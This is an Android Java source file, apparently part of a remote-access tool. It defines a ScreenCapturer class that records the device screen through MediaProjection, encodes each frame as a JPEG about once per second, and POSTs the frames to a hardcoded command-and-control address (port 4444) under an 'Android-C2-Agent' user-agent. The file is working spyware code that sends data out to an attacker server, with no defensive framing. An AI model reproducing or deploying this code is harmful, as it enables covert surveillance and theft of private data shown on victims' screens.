package com.ujicoba;

import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Handler;
import android.os.Looper;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;

public class ScreenCapturer {

    private static final String TAG = "ScreenCapturer";
    private static final String C2_BASE = "http://192.168.1.3:4444";
    private static final int FRAME_QUALITY = 70;
    private static final long MIN_FRAME_INTERVAL_MS = 1000;

    private final Context ctx;
    private MediaProjection projection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private int width, height, densityDpi;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    private volatile boolean capturing = false;
    private long lastFrameTime = 0;

    public ScreenCapturer(Context ctx) {
        this.ctx = ctx.getApplicationContext();
        DisplayMetrics dm = new DisplayMetrics();
        WindowManager wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
        wm.getDefaultDisplay().getRealMetrics(dm);
        this.width = dm.widthPixels;
        this.height = dm.heightPixels;
        this.densityDpi = dm.densityDpi;
    }

    public void start(int resultCode, Intent data, String deviceId) {
        if (projection != null) {
            Log.w(TAG, "Projection already active");
            return;
        }
        MediaProjectionManager mpm =
            (MediaProjectionManager) ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        projection = mpm.getMediaProjection(resultCode, data);
        if (projection == null) {
            Log.e(TAG, "getMediaProjection null");
            return;
        }

        projection.registerCallback(new MediaProjection.Callback() {
            @Override
            public void onStop() {
                Log.d(TAG, "Projection stopped by system");
                stop();
            }
        }, mainHandler);

        imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2);
        virtualDisplay = projection.createVirtualDisplay(
            "C2Capture",
            width, height, densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader.getSurface(),
            null, mainHandler
        );

        capturing = true;

        imageReader.setOnImageAvailableListener(reader -> {
            if (!capturing) return;
            Image image = null;
            try {
                image = reader.acquireLatestImage();
                if (image == null) return;

                long now = System.currentTimeMillis();
                if (now - lastFrameTime < MIN_FRAME_INTERVAL_MS) {
                    return;
                }
                lastFrameTime = now;

                byte[] jpeg = imageToJpeg(image);
                if (jpeg != null) {
                    sendFrame(jpeg, deviceId);
                }
            } catch (Exception e) {
                Log.e(TAG, "image listener error", e);
            } finally {
                if (image != null) image.close();
            }
        }, mainHandler);
    }

    private byte[] imageToJpeg(Image image) {
        try {
            Image.Plane plane = image.getPlanes()[0];
            ByteBuffer buffer = plane.getBuffer();
            int pixelStride = plane.getPixelStride();
            int rowStride = plane.getRowStride();
            int rowPadding = rowStride - pixelStride * width;

            Bitmap bmp = Bitmap.createBitmap(
                width + rowPadding / pixelStride,
                height,
                Bitmap.Config.ARGB_8888
            );
            bmp.copyPixelsFromBuffer(buffer);

            Bitmap cropped = Bitmap.createBitmap(bmp, 0, 0, width, height);
            if (cropped != bmp) bmp.recycle();

            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            cropped.compress(Bitmap.CompressFormat.JPEG, FRAME_QUALITY, baos);
            cropped.recycle();
            return baos.toByteArray();
        } catch (Exception e) {
            Log.e(TAG, "imageToJpeg error", e);
            return null;
        }
    }

    private void sendFrame(byte[] jpeg, String deviceId) {
        HttpURLConnection c = null;
        try {
            URL url = new URL(C2_BASE + "/frame");
            c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(10000);
            c.setReadTimeout(10000);
            c.setRequestProperty("X-Device-ID", deviceId);
            c.setRequestProperty("User-Agent", "Android-C2-Agent/1.0");
            c.setRequestProperty("Content-Type", "image/jpeg");
            c.setFixedLengthStreamingMode(jpeg.length);

            try (OutputStream os = c.getOutputStream()) {
                os.write(jpeg);
                os.flush();
            }
            int code = c.getResponseCode();
            Log.d(TAG, "frame -> " + code + " (" + jpeg.length / 1024 + " KB)");
        } catch (Exception e) {
            Log.e(TAG, "sendFrame error", e);
        } finally {
            if (c != null) c.disconnect();
        }
    }

    public void stop() {
        capturing = false;
        if (imageReader != null) {
            imageReader.setOnImageAvailableListener(null, null);
            imageReader.close();
            imageReader = null;
        }
        if (virtualDisplay != null) {
            virtualDisplay.release();
            virtualDisplay = null;
        }
        if (projection != null) {
            projection.stop();
            projection = null;
        }
    }

    public boolean isCapturing() {
        return capturing;
    }

    public static Intent createIntent(Context ctx) {
        MediaProjectionManager mpm =
            (MediaProjectionManager) ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        return mpm.createScreenCaptureIntent();
    }
}
